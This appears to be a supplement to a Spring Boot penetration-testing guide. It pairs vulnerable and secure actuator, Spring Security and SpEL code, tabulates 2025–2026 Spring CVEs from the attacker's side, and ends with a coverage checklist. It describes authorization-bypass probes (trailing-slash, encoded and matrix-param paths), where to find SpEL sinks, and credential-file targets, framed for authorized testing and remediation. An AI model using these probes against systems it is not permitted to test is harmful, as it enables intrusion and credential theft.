*Supplement researched and written 2026-11-19 (model: claude-opus-4-8). Sources: spring.io/security/cve-2022-22947 and spring.io/security/cve-2022-22965 (VMware/Spring advisories); CISA KEV (CVE-2022-22947); NVD CVE-2022-22965, CVE-2022-22963, CVE-2018-1273, CVE-2017-8046; HackTricks `spring-actuators` (blog.1nf1n1ty.team mirror); LandGrey/SpringBootVulExploit checklist; spaceraccoon "Remote Code Execution in Three Acts: Chaining Exposed Actuators and H2 Database"; pentest-tools.com Spring4Shell detect/exploit guide; Trend Micro and Microsoft Spring4Shell analyses. Fix versions and payload shapes verified against the primary advisories above; no CVE IDs, flags, or version numbers invented.*

---

## Supplement 2 — code pairs, current-year CVEs, and coverage closeout (added 2026-12-03)

*Source: spring.io/security advisories re-verified at write time for the 2025–2026 rows (CVE-2025-41243, CVE-2026-59414, CVE-2026-22753/22754, CVE-2026-41842/41850/41852/41853, CVE-2026-22737); Spring Boot actuator reference docs; Wiz actuator-misconfiguration research (2024). Extends the triage table and Supplement 1; nothing above was rewritten. Discipline unchanged — single-request, evidence-first, state-changing steps gated on written permission.*

### S11 — VULNERABLE / SECURE code pairs

Spring's failure modes live in configuration and security-config code as much as in handlers. The four pairs below are the root causes behind most of this document; cite the matching pair in your remediation section so the triager sees you understand the cause, not just the symptom.

**A. Actuator exposure (`application.properties` / `application.yml`).** One line is the difference between a monitoring endpoint and a public credential store.

```properties
# VULNERABLE — every endpoint on the main port, no auth (the single most common Spring finding)
management.endpoints.web.exposure.include=*

# SECURE — expose only health/info; keep writes off; move the rest to a firewalled port
management.endpoints.web.exposure.include=health,info
management.endpoints.access.default=none          # Boot 3.4+: deny endpoints not explicitly opened
management.server.port=9001                         # separate port — then actually firewall it (see S7)
management.endpoint.health.show-details=never       # no DB host / disk path leak
```

**B. Spring Security authorization for the management context (Java config).** A separate port does *not* inherit the main chain's rules, and a trailing `permitAll()` lets `/actuator/**` fall through.

```java
// VULNERABLE — management endpoints covered by no rule; /actuator/** hits permitAll()
http.authorizeHttpRequests(a -> a
    .requestMatchers("/api/**").authenticated()
    .anyRequest().permitAll());

// SECURE — actuator explicitly gated; default-deny; same rules on the management port
http.authorizeHttpRequests(a -> a
    .requestMatchers(EndpointRequest.toAnyEndpoint()).hasRole("ACTUATOR_ADMIN")
    .requestMatchers("/api/**").authenticated()
    .anyRequest().denyAll());
```

The attacker test for the vulnerable shape is the trailing-slash / path-normalization bypass: a `requestMatchers`/`EndpointRequest` rule that matches `/actuator/env` may *not* match `/actuator/env/` (**CVE-2026-59414**, Critical) — so when a secured actuator returns 401, re-probe every sensitive endpoint with a trailing slash, a doubled slash, a `;`-suffixed matrix param, and percent-encoding before concluding it is locked down.

**C. Expression (SpEL) sink.** Any place user input becomes an expression is RCE-adjacent; a restricted context is necessary but not sufficient.

```java
// VULNERABLE — user input parsed and evaluated as SpEL (StandardEvaluationContext allows T(...), Runtime)
@GetMapping("/calc")
public Object calc(@RequestParam String expr) {
    return new SpelExpressionParser().parseExpression(expr).getValue();
}

// SAFER — never evaluate untrusted input; if dynamic eval is unavoidable, restrict the context and cap work
SpelParserConfiguration cfg =
    new SpelParserConfiguration(null, null, false, false, /*maxOperations*/ 10_000);
EvaluationContext ctx = SimpleEvaluationContext.forReadOnlyDataBinding().build();   // no type refs, no Runtime
Object val = new SpelExpressionParser(cfg).parseExpression(expr).getValue(ctx);
```

Even a restricted/read-only context historically allowed arbitrary zero-argument method invocation (**CVE-2026-41852**), and an unbounded context lets one crafted expression exhaust CPU — the fix introduced a default `maxOperations=10000` guard (`EL1085E`) (**CVE-2026-41850**). If source is in scope, grep for `SpelExpressionParser`, `parseExpression`, `@Value("#{`, and `StandardEvaluationContext`; each is a candidate sink.

**D. Gateway route / env writes (config, not code).** The `/actuator/gateway` and writable `/actuator/env` surfaces turn the management API into an RCE primitive (S3, S5). The secure posture is to not expose them at all:

```properties
# VULNERABLE — gateway actuator reachable and unsecured → SpEL route filter or env property hijack
management.endpoints.web.exposure.include=gateway,env,refresh

# SECURE — never expose the write endpoints; if the gateway endpoint is truly needed, Security-gate it
management.endpoints.web.exposure.exclude=env,refresh,gateway,heapdump,shutdown,restart
```

Spring Cloud Gateway Server **WebFlux** specifically can be driven to modify the Spring Environment (SpEL property modification) through the exposed `gateway` actuator endpoint even where the classic CVE-2022-22947 route-filter path is patched (**CVE-2025-41243**, CVSS 10.0, WebFlux-only — WebMVC is not affected).

### S12 — Current-year CVE quick table (verified 2026-12-03)

Weighted to live 2025–2026 techniques. The 2022 cluster that still defines the core Spring kill-chain is covered in full above — Phase 4 (CVE-2022-22963), S5 (CVE-2022-22947), S9 (CVE-2022-22965), S8 (CVE-2018-1273 / CVE-2017-8046) — and is referenced here in one line rather than re-derived.

| Component | CVE | Problem (attacker view) | Fixed (OSS unless noted) |
|---|---|---|---|
| Spring Cloud Gateway Server **WebFlux** | CVE-2025-41243 (CVSS 10.0) | Exposed, unsecured `gateway` actuator endpoint → Spring Environment / SpEL property modification → RCE; a second path to the S3 property-hijack even where the 2022-22947 route filter is patched. **WebFlux only**; needs actuator + `exposure.include=gateway` reachable | 4.3.1 / 4.2.5; 4.1.x→4.1.11 and 3.1.x→3.1.11 Enterprise-only |
| Spring Boot | CVE-2026-59414 (Critical) | `EndpointRequest`/`PathRequest` security matchers mishandle trailing slashes → a secured actuator (or path-gated route) is reachable by appending `/`, bypassing the authorization rule | 4.1.3 / 4.0.10; 3.5.18 / 3.4.19 / 2.7.36 Enterprise-only |
| Spring Security | CVE-2026-22754 (High) | XML `<intercept-url servlet-path="...">`: the servlet path is omitted from matching, so the authorization rule never fires → authz bypass | 7.0.5 (6.x unaffected) |
| Spring Security | CVE-2026-22753 (High) | `securityMatchers(String)` + a servlet-path `PathPatternRequestMatcher.Builder` bean → requests miss the filter chain entirely, leaving authn **and** authz inactive on routes they were meant to cover | 7.0.5 (6.x unaffected) |
| Spring Framework | CVE-2026-41853 (Medium) | Multipart request smuggling: a crafted multipart body bypasses a content-inspecting WAF/proxy and reaches the app unchecked — a primitive for getting past an upstream filter | 7.0.8 / 6.2.19 |
| Spring Framework | CVE-2026-41852 (Low) | SpEL arbitrary zero-argument method invocation even in restricted/read-only contexts — raises the floor on any SpEL-injection sink (S11 pair C) | 7.0.8 / 6.2.19 |
| Spring Framework | CVE-2026-41850 (High) | Crafted SpEL → algorithmic DoS; fix adds default `maxOperations=10000` (`EL1085E`). One expression exhausts CPU on any app evaluating user SpEL | 7.0.8 / 6.2.19 |
| Spring Framework | CVE-2026-41842 (High) | Versioned static-resource requests resolve slowly and tie up HTTP connections → connection-exhaustion DoS. Needs filesystem static resources + versioned-resource config | 7.0.8 / 6.2.19 |
| Spring Framework | CVE-2026-22737 (Medium) | Script view templates (JRuby/Jython script engines) disclose files outside the configured template dirs when a `/**` mapping renders a view with no explicit name | 7.0.6 / 6.2.17 |

Two cautions when you pin a version against this table. First, **many 2026 fixes for older lines are Enterprise-Support-only** (3.x/2.7.x Spring Boot, 6.1/6.0/5.3 Spring Framework, 4.1/3.1 Spring Cloud Gateway) — an OSS deployment on an end-of-OSS-life branch has *no* free patch, so "it's on the latest 3.4.x" can still be exploitable; gate on the exact OSS fix version, not the branch. Second, **audit the deployed JARs, not the repo** — `BOOT-INF/lib/` in the fat JAR (or the container image) is ground truth; `pom.xml`/`build.gradle` can lag behind what shipped. Read `BOOT-INF/lib/spring-*-*.jar` filenames (they carry the version) or `META-INF/maven/.../pom.properties` once you have any file-read primitive.

### S13 — Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*: a claim you attacked hard and could not break is evidence; a ticked checklist is not. For each, record the method, the exact probes, the result, and the boundary you did not cross so any residual-risk note stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A sensitive actuator endpoint is reachable without auth | every sensitive `/actuator/*` (both 1.x root and 2.x `/actuator` prefixes, every alternate base-path) returns 401/403/404 (S1, S7) |
| A *secured* actuator is reachable by path trickery | trailing-slash, double-slash, encoded, matrix-param, and alternate-base variants all enforce the same authz (CVE-2026-59414 — S11-B) |
| The management port inherits the main port's security | the separate `management.server.port` enforces the same auth as the main chain (S7) |
| A heapdump or single-property `/env` read hands over a live secret | no `/actuator/heapdump`, and `/actuator/env/<prop>` never returns cleartext creds (masking holds on both the full dump and single-property reads — S3/S4) |
| User input reaches an expression engine | `${7*7}`/SpEL probes never evaluate (S8); no `routing-expression` header, gateway route filter, or `/env` write reaches a SpEL sink (Phase 4, S5, S11-C) |
| A single client can deny service | SpEL `maxOperations`, versioned-resource, and multipart probes each stall for only one request and the worker recovers (CVE-2026-41850/41842/41853) |
| On-disk / in-JAR config leaks credentials | no LFI/path-traversal reaches `BOOT-INF/classes/application.properties`, `application.yml`, or `~/.m2/settings.xml` (Phase 6) |
| The gateway trusts a forgeable registry or route source | Eureka registration and gateway route/env writes are authenticated and unreachable unauth (Phase 5, S5, CVE-2025-41243) |

The one claim you can rarely close from outside: whether the **deployed** dependency versions match the repo — container images and fat-JAR `BOOT-INF/lib/` can ship stale Spring jars long after the build files look patched. Name it as a build-hygiene requirement on the customer, not a property you verified of the running app, unless you have a file-read primitive to read the actual JAR versions.

## References

- Spring Boot Actuator — production-ready endpoints (exposure, security) — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html
- CVE-2025-41243, Spring Cloud Gateway Server WebFlux environment property modification (CVSS 10.0) — https://spring.io/security/cve-2025-41243
- Rapid7, CVE-2025-41243 preconditions (WebFlux-only, actuator `gateway` exposure) — https://www.rapid7.com/db/vulnerabilities/cve-2025-41243/
- CVE-2026-59414, Spring Boot authorization bypass via mismatched path normalization (trailing slash) — https://spring.io/security/CVE-2026-59414
- CVE-2026-22754, Spring Security — servlet path omitted from XML authorization-rule matching — https://spring.io/security/cve-2026-22754
- CVE-2026-22753, Spring Security — servlet path omitted from `securityMatchers` matching — https://spring.io/security/cve-2026-22753
- CVE-2026-41853, Spring Framework multipart request smuggling (WAF/proxy bypass) — https://spring.io/security/cve-2026-41853
- CVE-2026-41852, Spring Framework arbitrary method invocation in SpEL expressions — https://spring.io/security/cve-2026-41852
- CVE-2026-41850, Spring Framework algorithmic DoS via SpEL (`maxOperations=10000` guard) — https://spring.io/security/cve-2026-41850
- CVE-2026-41842, Spring Framework DoS via versioned resources in MVC/WebFlux — https://spring.io/security/cve-2026-41842
- CVE-2026-22737, Spring Framework improper path limitation with Script view templates — https://spring.io/security/cve-2026-22737
- CVE-2022-22947, Spring Cloud Gateway code injection (CISA KEV; S5) — https://spring.io/security/cve-2022-22947
- Wiz, Spring Boot Actuator misconfigurations (heapdump/env/gateway exposure data, 2024) — https://www.wiz.io/blog/spring-boot-actuator-misconfigurations
